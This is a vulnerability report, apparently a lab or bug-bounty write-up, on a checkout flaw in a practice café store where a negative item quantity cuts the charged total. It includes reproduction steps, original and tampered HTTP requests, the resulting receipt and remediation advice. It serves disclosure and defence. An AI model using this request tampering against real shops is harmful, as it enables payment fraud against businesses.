# Negative Item Quantity Manipulation Reduces Order Total and Allows Successful Purchase at a Reduced Price

## Description

**Affected URL:** https://upserve.pwnedbox.site/  
**Affected Endpoint:** `POST /index.php?action=place-order`

The checkout functionality is vulnerable to a business logic flaw because the server does not properly validate item quantities submitted during order placement.

After adding items to the cart and proceeding to checkout, I intercepted the order submission request and changed the quantity of one item from `2` to `-2`. The application accepted the modified quantity, calculated a negative subtotal for that item, and deducted it from the total amount of the other items.

As a result, I was able to reduce the order total from **$39.44 to $11.44** and successfully place the order. The order receipt confirmed that the payment was charged for the manipulated amount.

This allows customers to manipulate order quantities during checkout and pay significantly less than the intended amount.

## Steps to Reproduce

1. Visit https://upserve.pwnedbox.site
2. Open the Hacker Café store.
3. Add 2 Chocolate Brownies and 2 BreadPuddings to the cart.
4. Proceed to the checkout page.
5. Intercept the `POST /index.php?action=place-order` request using Burp Suite.
6. Locate the `quantity` field for one of the items inside the `order.charges.items` JSON array.
7. Change the Chocolate Brownie quantity from `2` to `-2`.
8. Forward the modified request to the server.
9. Observe that the application accepts the negative quantity and calculates a negative item total.
10. Complete the order.
11. Verify that the order is successfully placed and the card is charged **$11.44 instead of the original $39.44**.

## POC (Proof of Concept)

### 1. Original Request

The original checkout request contains a quantity of `2` for Chocolate Brownies.

```http
POST /index.php?action=place-order HTTP/2
Host: upserve.pwnedbox.site
Content-Type: application/json

{
  "order": {
    "charges": {
      "items": [
        {
          "name": "Chocolate Brownie",
          "price": 700,
          "quantity": 2,
          "total": 1400
        },
        {
          "name": "BreadPudding",
          "price": 900,
          "quantity": 2,
          "total": 1800
        }
      ],
      "taxes": 264,
      "tip": {
        "amount": 480
      },
      "total": 3944
    }
  },
  "order_total": 3944
}
```

### 2. Modified Request

I changed the Chocolate Brownie quantity from `2` to `-2` and modified its item total to `-1400`.

```http
POST /index.php?action=place-order HTTP/2
Host: upserve.pwnedbox.site
Content-Type: application/json

{
  "order": {
    "charges": {
      "items": [
        {
          "name": "Chocolate Brownie",
          "price": 700,
          "quantity": -2,
          "total": -1400
        },
        {
          "name": "BreadPudding",
          "price": 900,
          "quantity": 2,
          "total": 1800
        }
      ],
      "taxes": 264,
      "tip": {
        "amount": 480
      },
      "total": 3944
    }
  },
  "order_total": 3944
}
```

### 3. Observed Result

The application accepted the negative quantity and generated the order receipt with the following values:

| Item | Quantity | Unit Price | Total |
|---|---:|---:|---:|
| Chocolate Brownie | -2 | $7.00 | -$14.00 |
| BreadPudding | 2 | $9.00 | $18.00 |
| Tax | | | $2.64 |
| Tip | | | $4.80 |
| **Total Charged** | | | **$11.44** |

**Original order amount:** $39.44  
**Manipulated order amount:** $11.44  
**Amount saved through manipulation:** $28.00

The order was successfully placed, and the receipt displayed a confirmation that the card was charged **$11.44**.

### Screenshot Evidence

<img width="1911" height="1078" alt="Screenshot 2026-12-01 142841" src="https://github.com/user-attachments/assets/14be4609-c615-4faf-9b04-22a209c3c83d" />
<img width="1867" height="603" alt="Screenshot 2026-12-01 142553" src="https://github.com/user-attachments/assets/0a7fc397-836f-4941-ade8-a73781d21105" />
<img width="948" height="805" alt="Screenshot 2026-12-01 142353" src="https://github.com/user-attachments/assets/67ef5bde-866c-4a66-b426-ef9394b8140f" />


### Video PoC

```
https://drive.google.com/file/d/1f4brO19cnF69LBGvSX3FMwYJVQLl9Gmk/view?usp=sharing

```

## Impact

This vulnerability allows customers to manipulate item quantities during checkout and reduce the amount charged for their orders.

Potential impacts include:

- **Financial Loss:** The business may receive significantly less payment than the actual value of the order.
- **Order Price Manipulation:** Negative item quantities can generate negative subtotals that offset the price of other items.
- **Checkout Validation Bypass:** The checkout process accepts invalid quantities and processes orders using manipulated values.
- **Fraudulent Orders:** Attackers may exploit this issue to repeatedly place orders at reduced prices.
- **Revenue Loss:** Repeated exploitation may result in direct financial losses to the business.
- **Order and Inventory Inconsistency:** Negative quantities may result in inaccurate order records, inventory calculations, and sales reporting.

During testing, I changed the Chocolate Brownie quantity from `2` to `-2`, reducing the order total from **$39.44 to $11.44**. The order was successfully placed, and the receipt confirmed that the manipulated amount was charged.

## Remediation

1. Implement strict server-side validation for all item quantities.
2. Reject quantities less than `1` for items included in an order.
3. Do not trust client-submitted item prices, totals, taxes, tips, or payment amounts.
4. Recalculate item subtotals and the final order amount using trusted server-side product prices and validated quantities.
5. Validate the complete order before processing payment.
6. Ensure negative item totals cannot be used to offset the price of other items.
7. Reject orders containing invalid quantities or inconsistent calculated totals.
8. Ensure the payment processor receives only the verified server-calculated payable amount.

## References

- [CWE-20 – Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html)
- [CWE-1284 – Improper Validation of Specified Quantity in Input](https://cwe.mitre.org/data/definitions/1284.html)
- [OWASP – Business Logic Vulnerabilities](https://owasp.org/www-community/attacks/Business_logic_vulnerability)
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
